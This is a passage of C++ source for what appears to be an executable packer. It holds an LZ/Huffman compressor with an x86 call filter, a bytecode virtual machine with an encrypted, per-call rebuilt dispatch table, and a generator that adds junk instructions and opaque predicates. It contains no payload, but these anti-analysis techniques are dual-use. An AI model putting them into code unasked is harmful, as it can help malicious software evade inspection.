    BitR(const BYTE* p, size_t n) : p(p), n(n), pos(0), acc(0), nb(0) {}
    int get() {
        if (!nb) { if (pos >= n) return 0; acc = p[pos++]; nb = 8; }
        int v = (int)(acc & 1); acc >>= 1; nb--; return v;
    }
    uint32_t bits(int k) { uint32_t v = 0; for (int i = 0; i < k; i++) v |= (uint32_t)get() << i; return v; }
};

// canonical huff decode table
struct HC {
    uint16_t cnt[16], first[16], offs[16], sym[512];
};
static void hcInit(HC& h, const uint8_t* len, int n) {
    memset(h.cnt, 0, sizeof(h.cnt));
    for (int i = 0; i < n; i++) h.cnt[len[i]]++;
    h.cnt[0] = 0;
    uint32_t code = 0; int s = 0;
    for (int l = 1; l < 16; l++) {
        h.first[l] = (uint16_t)code;
        h.offs[l] = (uint16_t)s;
        code = (code + h.cnt[l]) << 1;
        s += h.cnt[l];
    }
    uint16_t o[16]; memcpy(o, h.offs, sizeof(o));
    for (int i = 0; i < n; i++) if (len[i]) h.sym[o[len[i]]++] = (uint16_t)i;
}
static int hcDec(BitR& br, const HC& h) {
    uint32_t c = 0;
    for (int l = 1; l <= 15; l++) {
        c = (c << 1) | (uint32_t)br.get();
        if (h.cnt[l] && c >= h.first[l] && c - h.first[l] < h.cnt[l]) {
            return h.sym[h.offs[l] + (c - h.first[l])];
        }
    }
    return -1;
}
// canonical codes
static void hcEnc(const uint8_t* len, int n, uint16_t* code) {
    int cnt[16] = {0};
    for (int i = 0; i < n; i++) cnt[len[i]]++;
    cnt[0] = 0;
    uint32_t nc[16]; uint32_t c = 0;
    for (int l = 1; l < 16; l++) { nc[l] = c; c = (c + cnt[l]) << 1; }
    for (int i = 0; i < n; i++) code[i] = len[i] ? (uint16_t)(nc[len[i]]++) : 0;
}
// huff code lengths from freqs, depth limited by freq scaling
static void huffLens(const uint32_t* freq0, int n, uint8_t* len) {
    memset(len, 0, n);
    int used = 0;
    for (int i = 0; i < n; i++) if (freq0[i]) used++;
    if (used == 0) return;
    if (used == 1) { for (int i = 0; i < n; i++) if (freq0[i]) len[i] = 1; return; }
    std::vector<uint32_t> f(freq0, freq0 + n);
    std::vector<int> pa, pb, ord;
    std::vector<uint32_t> ifq, lf;
    for (;;) {
        pa.clear(); pb.clear(); ifq.clear(); ord.clear(); lf.clear();
        for (int i = 0; i < n; i++) if (f[i]) ord.push_back(i);
        std::stable_sort(ord.begin(), ord.end(), [&](int a, int b) { return f[a] < f[b]; });
        for (int k : ord) lf.push_back(f[k]);
        size_t li = 0, iq = 0;
        while (lf.size() - li + ifq.size() - iq > 1) {
            int c1, c2;
            if (li < lf.size() && (iq >= ifq.size() || lf[li] <= ifq[iq])) c1 = (int)li++;
            else c1 = -(int)(iq++) - 1;
            if (li < lf.size() && (iq >= ifq.size() || lf[li] <= ifq[iq])) c2 = (int)li++;
            else c2 = -(int)(iq++) - 1;
            uint32_t s = (c1 >= 0 ? lf[c1] : ifq[-c1 - 1]) + (c2 >= 0 ? lf[c2] : ifq[-c2 - 1]);
            pa.push_back(c1); pb.push_back(c2); ifq.push_back(s);
        }
        int maxd = 0;
        std::vector<std::pair<int, int>> st;
        st.push_back({ -(int)ifq.size(), 1 });
        while (!st.empty()) {
            auto pr = st.back(); st.pop_back();
            if (pr.first >= 0) {
                len[ord[pr.first]] = (uint8_t)pr.second;
                if (pr.second > maxd) maxd = pr.second;
            } else {
                int t = -pr.first - 1;
                st.push_back({ pa[t], pr.second + 1 });
                st.push_back({ pb[t], pr.second + 1 });
            }
        }
        if (maxd <= 15) return;
        for (auto& v : f) if (v) v = (v + 1) >> 1;
    }
}
// dist bucket: sym covers [base, base + 2^extra)
static int lzdsym(uint32_t d) { return d <= 2 ? (int)d - 1 : 32 - __builtin_clz(d - 1); }
static uint32_t lzdbase(int s) { return s <= 1 ? (uint32_t)s + 1 : (1u << (s - 1)) + 1; }

// e8/e9 rel32 
static void lzflt(BYTE* b, size_t n) {
    for (size_t i = 0; i + 5 <= n; i++) {
        if (b[i] == 0xE8 || b[i] == 0xE9) {
            uint32_t v; memcpy(&v, b + i + 1, 4);
            v += (uint32_t)(i + 5);
            memcpy(b + i + 1, &v, 4);
            i += 4;
        }
    }
}
static void lzunflt(BYTE* b, size_t n) {
    for (size_t i = 0; i + 5 <= n; i++) {
        if (b[i] == 0xE8 || b[i] == 0xE9) {
            uint32_t v; memcpy(&v, b + i + 1, 4);
            v -= (uint32_t)(i + 5);
            memcpy(b + i + 1, &v, 4);
            i += 4;
        }
    }
}

Bytes lzPack(const Bytes& in) {
    if (in.empty()) {
        return {0, 0, 0, 0};
    }
    Bytes flt = in;
    lzflt(flt.data(), flt.size());
    const Bytes& fin = flt;
    const int n = (int)fin.size();
    const int MAXCHAIN = 4096;
    std::vector<int> head(LZ_HSIZE, -1), prev(n, -1);
    auto hash4 = [&](size_t p) -> int {
        if (p + 2 >= (size_t)n) return 0;
        unsigned h = fin[p];
        h = (h * 0x1000193u) ^ fin[p + 1];
        h = (h * 0x1000193u) ^ fin[p + 2];
        return h & (LZ_HSIZE - 1);
    };
    // match candidates per pos: each chain improvement is the closest source
    // for its length band (chains are newest first)
    const int MC = 16;
    std::vector<uint16_t> mlen(n, 0);
    std::vector<uint16_t> clen(n * MC, 0);
    std::vector<uint32_t> cdist(n * MC, 0);
    for (int i = 0; i < n; i++) {
        if (i + LZ_MINMATCH <= n) {
            int cur = head[hash4(i)];
            int lo = i - LZ_WINDOW; if (lo < 0) lo = 0;
            int cap = std::min(LZ_MAXMATCH, n - i);
            int bl = 0; int nc = 0;
            for (int c = 0; c < MAXCHAIN && cur >= lo; c++) {
                if (bl >= cap) break;
                if (cur + bl < n && fin[cur] == fin[i] && fin[cur + bl] == fin[i + bl]) {
                    int l = 1;
                    while (l < cap && fin[cur + l] == fin[i + l]) l++;
                    if (l > bl) {
                        bl = l;
                        if (nc < MC) { clen[i * MC + nc] = (uint16_t)l; cdist[i * MC + nc] = (uint32_t)(i - cur); nc++; }
                        if (l >= cap) break;
                    }
                }
                cur = prev[cur];
                if (cur < 0) break;
            }
            if (bl >= LZ_MINMATCH) mlen[i] = (uint16_t)bl;
        }
        if (i + 2 < n) { int h = hash4(i); prev[i] = head[h]; head[h] = i; }
    }
    // optimal parse
    std::vector<double> symB(512), dstB(LZ_DTAB);
    std::vector<uint32_t> fSym(512, 0), fDst(LZ_DTAB, 0);
    std::vector<uint16_t> tlen(n, 0);
    std::vector<uint32_t> tdist(n, 0);
    std::vector<double> cost(n + 1, 0.0);
    double bestBits = 1e30;
    std::vector<uint16_t> btlen(n);
    std::vector<uint32_t> btdist(n);
    std::vector<uint32_t> bSym(512), bDst(LZ_DTAB);
    for (int variant = 0; variant < 4; variant++) {
    double litI = 9.5, lenI = 8.0, dstI = 5.5;
    if (variant == 1) { lenI = 4.0; dstI = 2.5; }
    if (variant == 2) { lenI = 12.0; dstI = 8.5; }
    if (variant == 3) { litI = 7.0; lenI = 6.0; dstI = 4.0; }
    for (int k = 0; k < 512; k++) symB[k] = (k < 256) ? litI : lenI;
    for (int k = 0; k < LZ_DTAB; k++) dstB[k] = dstI;
    for (int pass = 0; pass < 6; pass++) {
        for (int i = n - 1; i >= 0; i--) {
            double best = symB[fin[i]] + cost[i + 1];
            uint16_t bl = 0; uint32_t bd = 0;
            int nc = 0;
            while (nc < MC && clen[i * MC + nc] >= LZ_MINMATCH) nc++;
            // candidates are closest -> farthest with rising lengths: each
            // covers the length band up to its own with the closest source
            int prev = LZ_MINMATCH - 1;
            for (int ci = 0; ci < nc; ci++) {
                int L = clen[i * MC + ci];
                uint32_t d = cdist[i * MC + ci];
                int ds = lzdsym(d);
                double db = dstB[ds] + (ds <= 1 ? 0 : ds - 1);
                if (L > prev) {
                    for (int j = L; j > prev; j--) {
                        double c = symB[256 + j - 3] + db + cost[i + j];
                        if (c < best) { best = c; bl = (uint16_t)j; bd = d; }
                    }
                    prev = L;
                }
            }
            cost[i] = best; tlen[i] = bl; tdist[i] = bd;
        }
        std::fill(fSym.begin(), fSym.end(), 0);
        std::fill(fDst.begin(), fDst.end(), 0);
        {
            int i = 0; uint32_t hist[4] = {0, 0, 0, 0};
            while (i < n) {
                if (tlen[i]) {
                    fSym[256 + tlen[i] - 3]++;
                    int rk = -1;
                    for (int h = 0; h < 4; h++) if (tdist[i] == hist[h]) { rk = h; break; }
                    if (rk < 0) fDst[lzdsym(tdist[i])]++;
                    else fDst[LZ_REP + rk]++;
                    for (int h = 3; h > 0; h--) hist[h] = hist[h - 1];
                    hist[0] = tdist[i];
                    i += tlen[i];
                } else {
                    fSym[fin[i]]++; i++;
                }
            }
        }
        // score by emitted bits under these stats
        {
            uint8_t ts2[512], td2[LZ_DTAB];
            huffLens(fSym.data(), 512, ts2);
            huffLens(fDst.data(), LZ_DTAB, td2);
            double bits = 0;
            int i2 = 0; uint32_t hist2[4] = {0,0,0,0};
            while (i2 < n) {
                if (tlen[i2]) {
                    bits += ts2[256 + tlen[i2] - 3];
                    uint32_t d2 = tdist[i2];
                    int rk = -1;
                    for (int h = 0; h < 4; h++) if (d2 == hist2[h]) { rk = h; break; }
                    if (rk < 0) { int ss = lzdsym(d2); bits += td2[ss] + (ss > 1 ? ss - 1 : 0); }
                    else bits += td2[LZ_REP + rk];
                    for (int h = 3; h > 0; h--) hist2[h] = hist2[h-1];
                    hist2[0] = d2;
                    i2 += tlen[i2];
                } else { bits += ts2[fin[i2]]; i2++; }
            }
            if (bits < bestBits) {
                bestBits = bits;
                memcpy(btlen.data(), tlen.data(), n * sizeof(uint16_t));
                memcpy(btdist.data(), tdist.data(), n * sizeof(uint32_t));
                bSym = fSym; bDst = fDst;
            }
        }
        if (pass == 5) break;
        uint8_t ts[512], td[LZ_DTAB];
        huffLens(fSym.data(), 512, ts);
        huffLens(fDst.data(), LZ_DTAB, td);
        for (int k = 0; k < 512; k++) symB[k] = ts[k] ? ts[k] : 1e9;
        for (int k = 0; k < LZ_DTAB; k++) dstB[k] = td[k] ? td[k] : 1e9;
    }
    }
    tlen = btlen; tdist = btdist;
    fSym = bSym; fDst = bDst;
    uint8_t ts[512], td[LZ_DTAB];
    huffLens(fSym.data(), 512, ts);
    huffLens(fDst.data(), LZ_DTAB, td);
    uint16_t sc[512], dc[LZ_DTAB];
    hcEnc(ts, 512, sc); hcEnc(td, LZ_DTAB, dc);
    Bytes out;
    DWORD sz = (DWORD)n;
    for (int i = 0; i < 4; i++) out.push_back((sz >> (i * 8)) & 0xFF);
    auto wrT = [&](const uint8_t* l, int c) {
        for (int i = 0; i < c; i += 2) {
            BYTE b = l[i] & 0xF;
            if (i + 1 < c) b |= (l[i + 1] & 0xF) << 4;
            out.push_back(b);
        }
    };
    wrT(ts, 512); wrT(td, LZ_DTAB);
    BitW bw(&out);
    int i = 0; uint32_t hist[4] = {0, 0, 0, 0};
    while (i < n) {
        if (tlen[i]) {
            int L = tlen[i]; uint32_t d = tdist[i]; int s = lzdsym(d);
            bw.putM(sc[256 + L - 3], ts[256 + L - 3]);
            int rk = -1;
            for (int h = 0; h < 4; h++) if (d == hist[h]) { rk = h; break; }
            if (rk < 0) {
                bw.putM(dc[s], td[s]);
                if (s > 1) bw.put(d - lzdbase(s), s - 1);
            } else {
                bw.putM(dc[LZ_REP + rk], td[LZ_REP + rk]);
            }
            for (int h = 3; h > 0; h--) hist[h] = hist[h - 1];
            hist[0] = d;
            i += L;
        } else {
            bw.putM(sc[fin[i]], ts[fin[i]]);
            i++;
        }
    }
    bw.flush();
    return out;
}

Bytes lzUnpack(const Bytes& in) {
    if (in.size() < 4) return {};
    DWORD sz = in[0] | (in[1] << 8) | (in[2] << 16) | (in[3] << 24);
    if (sz == 0) return {};
    if (in.size() < 4 + LZ_HSZ) return {};
    uint8_t ts[512], td[LZ_DTAB];
    {
        const BYTE* q = in.data() + 4;
        auto rdT = [&](uint8_t* l, int c) {
            for (int i = 0; i < c; i++) {
                BYTE b = q[i >> 1];
                l[i] = (i & 1) ? (b >> 4) : (b & 0xF);
            }
            q += (c + 1) / 2;
        };
        rdT(ts, 512); rdT(td, LZ_DTAB);
    }
    HC hSym, hDst;
    hcInit(hSym, ts, 512); hcInit(hDst, td, LZ_DTAB);
    BitR br(in.data() + 4 + LZ_HSZ, in.size() - 4 - LZ_HSZ);
    Bytes out;
    out.reserve(sz);
    uint32_t hist[4] = {0, 0, 0, 0};
    while (out.size() < sz) {
        int s = hcDec(br, hSym);
        if (s < 0) return {};
        if (s < 256) {
            out.push_back((BYTE)s);
        } else {
            int len = s - 256 + 3;
            int ds = hcDec(br, hDst);
            if (ds < 0 || ds >= LZ_DTAB) return {};
            uint32_t d;
            if (ds >= LZ_REP) {
                d = hist[ds - LZ_REP];
            } else {
                d = lzdbase(ds) + (ds > 1 ? br.bits(ds - 1) : 0);
            }
            for (int h = 3; h > 0; h--) hist[h] = hist[h - 1];
            hist[0] = d;
            if (d == 0 || d > out.size()) return {};
            size_t src = out.size() - d;
            for (int k = 0; k < len; k++) out.push_back(out[src + k]);
        }
    }
    if (out.size() != sz) return {};
    lzunflt(out.data(), out.size());
    return out;
}

// packer reads live offsets via this
__attribute__((used)) static intptr_t g_off[NUM_OPS];
__attribute__((used)) static intptr_t* g_vmOffPtr = g_off;

void vmRun(BYTE* data, uint64_t dataSz, const BYTE* code, size_t codesz, const BYTE* dec, const uint64_t* dispOff, uint64_t dispKey, uint64_t k1, uint64_t k2) {
    // r0=data, r1=sz, r2=i, r3/4=key, r5=const, r6-8=tmp
    uint64_t r[9] = {};
    r[0] = (uint64_t)(uintptr_t)data;
    r[1] = dataSz;
    r[3] = k1; r[4] = k2; // keys live in regs, not bytecode
    size_t ip = 0;

    // populate offset table each call
    if (dispKey) {
        for (int i = 0; i < NUM_OPS; i++) {
            g_off[i] = (intptr_t)(dispOff[i] ^ dispKey);
        }
    } else {
            g_off[0] = (intptr_t)(uintptr_t)&&hlt_l - (intptr_t)(uintptr_t)&&hlt_l;
            g_off[1] = (intptr_t)(uintptr_t)&&nop_l - (intptr_t)(uintptr_t)&&hlt_l;
            g_off[2] = (intptr_t)(uintptr_t)&&ldi_l - (intptr_t)(uintptr_t)&&hlt_l;
            g_off[3] = (intptr_t)(uintptr_t)&&mov_l - (intptr_t)(uintptr_t)&&hlt_l;
            g_off[4] = (intptr_t)(uintptr_t)&&add_l - (intptr_t)(uintptr_t)&&hlt_l;
            g_off[5] = (intptr_t)(uintptr_t)&&sub_l - (intptr_t)(uintptr_t)&&hlt_l;
            g_off[6] = (intptr_t)(uintptr_t)&&mul_l - (intptr_t)(uintptr_t)&&hlt_l;
            g_off[7] = (intptr_t)(uintptr_t)&&xor_l - (intptr_t)(uintptr_t)&&hlt_l;
            g_off[8] = (intptr_t)(uintptr_t)&&and_l - (intptr_t)(uintptr_t)&&hlt_l;
            g_off[9] = (intptr_t)(uintptr_t)&&or_l  - (intptr_t)(uintptr_t)&&hlt_l;
            g_off[10] = (intptr_t)(uintptr_t)&&shl_l - (intptr_t)(uintptr_t)&&hlt_l;
            g_off[11] = (intptr_t)(uintptr_t)&&shr_l - (intptr_t)(uintptr_t)&&hlt_l;
            g_off[12] = (intptr_t)(uintptr_t)&&rol_l - (intptr_t)(uintptr_t)&&hlt_l;
            g_off[13] = (intptr_t)(uintptr_t)&&ror_l - (intptr_t)(uintptr_t)&&hlt_l;
            g_off[14] = (intptr_t)(uintptr_t)&&not_l - (intptr_t)(uintptr_t)&&hlt_l;
            g_off[15] = (intptr_t)(uintptr_t)&&addi_l - (intptr_t)(uintptr_t)&&hlt_l;
            g_off[16] = (intptr_t)(uintptr_t)&&xori_l - (intptr_t)(uintptr_t)&&hlt_l;
            g_off[17] = (intptr_t)(uintptr_t)&&andi_l - (intptr_t)(uintptr_t)&&hlt_l;
            g_off[18] = (intptr_t)(uintptr_t)&&muli_l - (intptr_t)(uintptr_t)&&hlt_l;
            g_off[19] = (intptr_t)(uintptr_t)&&roli_l - (intptr_t)(uintptr_t)&&hlt_l;
            g_off[20] = (intptr_t)(uintptr_t)&&rori_l - (intptr_t)(uintptr_t)&&hlt_l;
            g_off[21] = (intptr_t)(uintptr_t)&&ldb_l - (intptr_t)(uintptr_t)&&hlt_l;
            g_off[22] = (intptr_t)(uintptr_t)&&stb_l - (intptr_t)(uintptr_t)&&hlt_l;
            g_off[23] = (intptr_t)(uintptr_t)&&cmp_l - (intptr_t)(uintptr_t)&&hlt_l;
            g_off[24] = (intptr_t)(uintptr_t)&&jmp_l - (intptr_t)(uintptr_t)&&hlt_l;
            g_off[25] = (intptr_t)(uintptr_t)&&jnz_l - (intptr_t)(uintptr_t)&&hlt_l;
            g_off[26] = (intptr_t)(uintptr_t)&&call_l - (intptr_t)(uintptr_t)&&hlt_l;
            g_off[27] = (intptr_t)(uintptr_t)&&ret_l - (intptr_t)(uintptr_t)&&hlt_l;
    }

    // build dispatch from offsets
    void* dispatch[NUM_OPS];
    {
        intptr_t base = (intptr_t)(uintptr_t)&&hlt_l;
        for (int i = 0; i < NUM_OPS; i++) {
            dispatch[i] = (void*)(base + g_off[i]);
        }
    }

dispatch:;
    if (ip >= codesz) return;
    { static size_t _nc = 0;
    if ((++_nc & 63) == 0) noiseDecrypt();
    uint8_t b = code[ip++];
    uint8_t op = dec[((b >> 6) & 3) * 8 + (b & 7)];
    if (op >= NUM_OPS) return;
    goto *dispatch[op]; }

hlt_l:
    return;
nop_l:
    goto dispatch;
ldi_l:
    {
        if (ip >= codesz) goto dispatch;
        uint8_t reg = code[ip++];
        if (reg >= 9) return;
        ip += 8;
        if (ip > codesz) goto dispatch;
        uint64_t v = 0;
        for (int i = 0; i < 8; i++) {
            v |= (uint64_t)code[ip - 8 + i] << (i*8);
        }
        r[reg] = v;
    }
    goto dispatch;
mov_l:
    {
        if (ip + 1 >= codesz) goto dispatch;
        uint8_t d = code[ip++], s = code[ip++];
        if (d >= 9 || s >= 9) return;
        r[d] = r[s];
    }
    goto dispatch;
add_l:
    {
        if (ip + 1 >= codesz) goto dispatch;
        uint8_t d = code[ip++], s = code[ip++];
        if (d >= 9 || s >= 9) return;
        r[d] += r[s];
    }
    goto dispatch;
sub_l:
    {
        if (ip + 1 >= codesz) goto dispatch;
        uint8_t d = code[ip++], s = code[ip++];
        if (d >= 9 || s >= 9) return;
        r[d] -= r[s];
    }
    goto dispatch;
mul_l:
    {
        if (ip + 1 >= codesz) goto dispatch;
        uint8_t d = code[ip++], s = code[ip++];
        if (d >= 9 || s >= 9) return;
        r[d] *= r[s];
    }
    goto dispatch;
xor_l:
    {
        if (ip + 1 >= codesz) goto dispatch;
        uint8_t d = code[ip++], s = code[ip++];
        if (d >= 9 || s >= 9) return;
        r[d] ^= r[s];
    }
    goto dispatch;
and_l:
    {
        if (ip + 1 >= codesz) goto dispatch;
        uint8_t d = code[ip++], s = code[ip++];
        if (d >= 9 || s >= 9) return;
        r[d] &= r[s];
    }
    goto dispatch;
or_l:
    {
        if (ip + 1 >= codesz) goto dispatch;
        uint8_t d = code[ip++], s = code[ip++];
        if (d >= 9 || s >= 9) return;
        r[d] |= r[s];
    }
    goto dispatch;
shl_l:
    {
        if (ip + 1 >= codesz) goto dispatch;
        uint8_t reg = code[ip++], n = code[ip++] & 63;
        if (reg >= 9) return;
        r[reg] <<= n;
    }
    goto dispatch;
shr_l:
    {
        if (ip + 1 >= codesz) goto dispatch;
        uint8_t reg = code[ip++], n = code[ip++] & 63;
        if (reg >= 9) return;
        r[reg] >>= n;
    }
    goto dispatch;
rol_l:
    {
        if (ip + 1 >= codesz) goto dispatch;
        uint8_t reg = code[ip++], n = code[ip++] & 63;
        if (reg >= 9) return;
        if (n) r[reg] = (r[reg] << n) | (r[reg] >> (64 - n));
    }
    goto dispatch;
ror_l:
    {
        if (ip + 1 >= codesz) goto dispatch;
        uint8_t reg = code[ip++], n = code[ip++] & 63;
        if (reg >= 9) return;
        if (n) r[reg] = (r[reg] >> n) | (r[reg] << (64 - n));
    }
    goto dispatch;
not_l:
    {
        if (ip >= codesz) goto dispatch;
        uint8_t reg = code[ip++];
        if (reg >= 9) return;
        r[reg] = ~r[reg];
    }
    goto dispatch;
addi_l:
    {
        if (ip >= codesz) goto dispatch;
        uint8_t reg = code[ip++];
        if (reg >= 9) return;
        ip += 8;
        if (ip > codesz) goto dispatch;
        uint64_t v = 0;
        for (int i = 0; i < 8; i++) v |= (uint64_t)code[ip - 8 + i] << (i*8);
        r[reg] += v;
    }
    goto dispatch;
xori_l:
    {
        if (ip >= codesz) goto dispatch;
        uint8_t reg = code[ip++];
        if (reg >= 9) return;
        ip += 8;
        if (ip > codesz) goto dispatch;
        uint64_t v = 0;
        for (int i = 0; i < 8; i++) v |= (uint64_t)code[ip - 8 + i] << (i*8);
        r[reg] ^= v;
    }
    goto dispatch;
andi_l:
    {
        if (ip >= codesz) goto dispatch;
        uint8_t reg = code[ip++];
        if (reg >= 9) return;
        ip += 8;
        if (ip > codesz) goto dispatch;
        uint64_t v = 0;
        for (int i = 0; i < 8; i++) v |= (uint64_t)code[ip - 8 + i] << (i*8);
        r[reg] &= v;
    }
    goto dispatch;
muli_l:
    {
        if (ip >= codesz) goto dispatch;
        uint8_t reg = code[ip++];
        if (reg >= 9) return;
        ip += 8;
        if (ip > codesz) goto dispatch;
        uint64_t v = 0;
        for (int i = 0; i < 8; i++) v |= (uint64_t)code[ip - 8 + i] << (i*8);
        r[reg] *= v;
    }
    goto dispatch;
roli_l:
    {
        if (ip + 1 >= codesz) goto dispatch;
        uint8_t reg = code[ip++], n = code[ip++] & 63;
        if (reg >= 9) return;
        if (n) r[reg] = (r[reg] << n) | (r[reg] >> (64 - n));
    }
    goto dispatch;
rori_l:
    {
        if (ip + 1 >= codesz) goto dispatch;
        uint8_t reg = code[ip++], n = code[ip++] & 63;
        if (reg >= 9) return;
        if (n) r[reg] = (r[reg] >> n) | (r[reg] << (64 - n));
    }
    goto dispatch;
ldb_l:
    {
        if (ip + 2 >= codesz) goto dispatch;
        uint8_t d = code[ip++], b = code[ip++], idx = code[ip++];
        if (d >= 9 || b >= 9 || idx >= 9) return;
        if (r[idx] >= r[1]) return;
        r[d] = ((BYTE*)(uintptr_t)r[b])[r[idx]];
    }
    goto dispatch;
stb_l:
    {
        if (ip + 2 >= codesz) goto dispatch;
        uint8_t b = code[ip++], idx = code[ip++], s = code[ip++];
        if (b >= 9 || idx >= 9 || s >= 9) return;
        if (r[idx] >= r[1]) return;
        ((BYTE*)(uintptr_t)r[b])[r[idx]] = (BYTE)r[s];
    }
    goto dispatch;
cmp_l:
    {
        if (ip + 2 >= codesz) goto dispatch;
        uint8_t d = code[ip++], a = code[ip++], b2 = code[ip++];
        if (d >= 9 || a >= 9 || b2 >= 9) return;
        r[d] = r[a] < r[b2] ? 1 : 0;
    }
    goto dispatch;
jmp_l:
    {
        if (ip + 4 > codesz) goto dispatch;
        int32_t off = 0;
        memcpy(&off, &code[ip], 4);
        ip = (size_t)((int64_t)(ip + 4) + off);
    }
    goto dispatch;
jnz_l:
    {
        if (ip >= codesz) goto dispatch;
        uint8_t reg = code[ip++];
        if (reg >= 9) return;
        if (ip + 4 > codesz) goto dispatch;
        int32_t off = 0;
        memcpy(&off, &code[ip], 4);
        ip += 4;
        if (r[reg]) ip = (size_t)((int64_t)ip + off);
    }
    goto dispatch;
call_l:
    {
        if (ip + 4 > codesz) goto dispatch;
        int32_t off = 0;
        memcpy(&off, &code[ip], 4);
        r[7] = ip + 4;
        ip = (size_t)((int64_t)(ip + 4) + off);
    }
    goto dispatch;
ret_l:
    {
        ip = (size_t)r[7];
    }
    goto dispatch;
}

static void eOp(Bytes& bc, const BYTE* enc, int op) { bc.push_back(enc[op]); }
static void eR(Bytes& bc, uint8_t r) { bc.push_back(r); }
static void e64(Bytes& bc, uint64_t v) { for (int i = 0; i < 8; i++) bc.push_back((v >> (i*8)) & 0xFF); }
static void e32(Bytes& bc, int32_t v) { uint32_t u = (uint32_t)v; for (int i = 0; i < 4; i++) bc.push_back((u >> (i*8)) & 0xFF); }

// key schedule pieces, seed from the enc tables so no mix
// constant is a literall
static uint64_t vmMix(uint64_t x, uint64_t s) {
    uint64_t r = (x ^ s) & 31;
    if (r) x = (x << r) | (x >> (64 - r));
    return x ^ (s + r);
}
struct VMK { uint64_t a, b, s; };
static void vmkInit(VMK& k, uint64_t sk, const uint8_t ph[8]) {
    k.a = sk; memcpy(&k.b, ph, 8);
    k.s = 0;
    for (int i = 0; i < 12; i++) k.s = (k.s << 8) | _ed_k32[i];
}
static void vmkStep(VMK& k, int n) {
    while (n--) {
        k.s ^= k.a + n;
        k.a = vmMix(k.a, k.s) ^ (k.b >> (k.s & 7));
        k.s ^= k.b * (n | 1);
        k.b = vmMix(k.b, k.s) ^ (k.a << (k.s & 7));
    }
}
static void vmkFin(VMK& k, uint64_t& k1, uint64_t& k2) {
    k1 = k.a ^ k.s;
    k2 = k.b ^ (k.a >> 32) ^ k.s;
}

Bytes makeVmProgram(const BYTE* enc, uint32_t seed,
                    const uint32_t* canOff, const BYTE* canExp, BYTE canCnt) {
    Bytes bc;

    // per build junk rng
    uint32_t js = seed ? seed : 1;
    auto jrand = [&]() { js ^= js << 13; js ^= js >> 17; js ^= js << 5; return js; };
    auto junk = [&]() {
        eOp(bc,enc,LDI_I); eR(bc,8); e64(bc, ((uint64_t)jrand() << 32) ^ jrand());
        int n = 1 + (jrand() & 3);
        for (int i = 0; i < n; i++) {
            switch (jrand() % 6) {
            case 0: eOp(bc,enc,ROLI_I); eR(bc,8); eR(bc,jrand()&63); break;
            case 1: eOp(bc,enc,RORI_I); eR(bc,8); eR(bc,jrand()&63); break;
            case 2: eOp(bc,enc,XORI_I); eR(bc,8); e64(bc,jrand()); break;
            case 3: eOp(bc,enc,ADDI_I); eR(bc,8); e64(bc,jrand()); break;
            case 4: eOp(bc,enc,MULI_I); eR(bc,8); e64(bc,jrand()|1); break;
            default: eOp(bc,enc,NOP_I); break;
            }
        }
    };

    eOp(bc,enc,LDI_I); eR(bc,2); e64(bc,0);
    eOp(bc,enc,LDI_I); eR(bc,5); e64(bc,0x9E3779B97F4A7C15ull); // φ
    eOp(bc,enc,NOP_I); // junk
    eOp(bc,enc,MOV_I); eR(bc,6); eR(bc,6); // junk
    if (jrand() & 1) junk();

    // coffee before cream
    eOp(bc,enc,LDI_I); eR(bc,6); e64(bc,0xCAFE);
    eOp(bc,enc,LDI_I); eR(bc,7); e64(bc,0xCAFF);
    eOp(bc,enc,CMP_I); eR(bc,8); eR(bc,6); eR(bc,7);
    eOp(bc,enc,JNZ_I); eR(bc,8);
    int opqPatch = (int)bc.size(); e32(bc, 0); // Jumps over if true
    eOp(bc,enc,HLT_I); // Trap if jumped
    int opqEnd = (int)bc.size();
    { int32_t off = opqEnd - (opqPatch + 4); memcpy(&bc[opqPatch], &off, 4); }

    // xor self -> 0
    eOp(bc,enc,LDI_I); eR(bc,6); e64(bc,0xDEADBEEFCAFEBABEull);
    eOp(bc,enc,XOR_I); eR(bc,6); eR(bc,6);
    eOp(bc,enc,LDI_I); eR(bc,7); e64(bc,1);
    eOp(bc,enc,CMP_I); eR(bc,8); eR(bc,6); eR(bc,7);
    eOp(bc,enc,JNZ_I); eR(bc,8);
    int opq2Patch = (int)bc.size(); e32(bc, 0);
    eOp(bc,enc,HLT_I);
    int opq2End = (int)bc.size();
    { int32_t off = opq2End - (opq2Patch + 4); memcpy(&bc[opq2Patch], &off, 4); }

    // 0x1337 < 0xBEEF
    eOp(bc,enc,LDI_I); eR(bc,6); e64(bc,0x1337);
    eOp(bc,enc,LDI_I); eR(bc,7); e64(bc,0xBEEF);
    eOp(bc,enc,CMP_I); eR(bc,8); eR(bc,6); eR(bc,7);
    eOp(bc,enc,JNZ_I); eR(bc,8);
    int opq3Patch = (int)bc.size(); e32(bc, 0);
    eOp(bc,enc,HLT_I);
    int opq3End = (int)bc.size();
    { int32_t off = opq3End - (opq3Patch + 4); memcpy(&bc[opq3Patch], &off, 4); }
    if (jrand() & 1) junk();

    // opaque
    eOp(bc,enc,MOV_I); eR(bc,6); eR(bc,3);
    eOp(bc,enc,XOR_I); eR(bc,6); eR(bc,3); // r6 = 0
    eOp(bc,enc,CMP_I); eR(bc,6); eR(bc,6); eR(bc,5); // r6 = (0 < 1) = 1
    eOp(bc,enc,JNZ_I); eR(bc,6);
    int opq5Patch = (int)bc.size(); e32(bc,0);
    eOp(bc,enc,HLT_I); // trap if zero (never)
    int opq5End = (int)bc.size();
    { int32_t o = opq5End - (opq5Patch + 4); memcpy(&bc[opq5Patch], &o, 4); }

    // opaque
    eOp(bc,enc,ANDI_I); eR(bc,8); e64(bc,1); // r8 = (junk) & 1 
    eOp(bc,enc,CMP_I); eR(bc,6); eR(bc,5); eR(bc,8); // r6 = (1 < r8), always 0
    eOp(bc,enc,JNZ_I); eR(bc,6); // never jumps
    int opq6Patch = (int)bc.size(); e32(bc,0);
    { // dead block
        eOp(bc,enc,ROL_I); eR(bc,8); eR(bc,8);
        eOp(bc,enc,MULI_I); eR(bc,8); e64(bc,0x517CC1B7);
        eOp(bc,enc,NOP_I);
    }
    int opq6End = (int)bc.size();
    { int32_t o = opq6End - (opq6Patch + 4); memcpy(&bc[opq6Patch], &o, 4); }
    if (jrand() & 1) junk();

    int loopPos = (int)bc.size();

    eOp(bc,enc,CMP_I); eR(bc,7); eR(bc,2); eR(bc,1);
    eOp(bc,enc,JNZ_I); eR(bc,7);
    int jnzPatch = (int)bc.size(); e32(bc, 0);
    // JMP to canary block (patched later)
    eOp(bc,enc,JMP_I);
    int exitPatch = (int)bc.size(); e32(bc, 0);

    int bodyPos = (int)bc.size();
    { int32_t off = bodyPos - (jnzPatch + 4); memcpy(&bc[jnzPatch], &off, 4); }

    // 0 < ~0
